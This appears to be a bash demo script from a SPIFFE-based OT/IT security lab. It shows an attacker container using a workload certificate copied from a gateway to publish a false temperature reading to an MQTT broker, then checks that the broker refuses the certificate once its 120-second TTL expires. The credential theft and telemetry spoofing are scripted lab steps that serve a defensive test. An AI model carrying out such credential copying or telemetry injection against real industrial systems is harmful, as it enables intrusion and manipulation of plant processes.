#!/bin/bash
# Honest limit: root on the gateway can copy the SVID. The damage window = the TTL.
. "$(dirname "$0")/lib.sh"
title "10 · Stolen SVID: works only until it expires"
on gateway-l3 -- 'tar -C /run/svid -cf /tmp/stolen.tar collector'
docker cp spiffe-ot-it-gateway-l3-1:/tmp/stolen.tar /tmp/spiffe-ot-it-stolen.tar && docker cp /tmp/spiffe-ot-it-stolen.tar spiffe-ot-it-attacker-1:/tmp/stolen.tar
on attacker -- 'tar -C /tmp -xf /tmp/stolen.tar && /apps/svid_info.sh /tmp/collector/svid.pem | grep -E "notAfter|URI"'
expect_ok "ATTACK WORKS for now: attacker publishes as line 3 with the stolen SVID" on attacker -- 'python3 /apps/mqtt_probe.py --mode mtls --certdir /tmp/collector --pub fabrica/martorell/linia3/telemetry "{\"Temperature\":999}"'
say "Waiting until the stolen certificate expires (TTL 120 s)..."
end=$(on attacker -- 'date -d "$(openssl x509 -in /tmp/collector/svid.pem -noout -enddate | cut -d= -f2)" +%s'); now=$(date +%s)
sleep $(( end - now + 3 > 0 ? end - now + 3 : 0 ))
expect_fail "stolen SVID expired: broker refuses it" on attacker -- 'python3 /apps/mqtt_probe.py --mode mtls --certdir /tmp/collector --pub fabrica/martorell/linia3/telemetry "{\"Temperature\":999}" --timeout 4'
expect_ok "the real collector goes on (it got a new SVID)" on historian historian -- 'python3 /apps/mqtt_probe.py --mode mtls --certdir /run/svid/historian --sub fabrica/martorell/linia3/telemetry'
finish
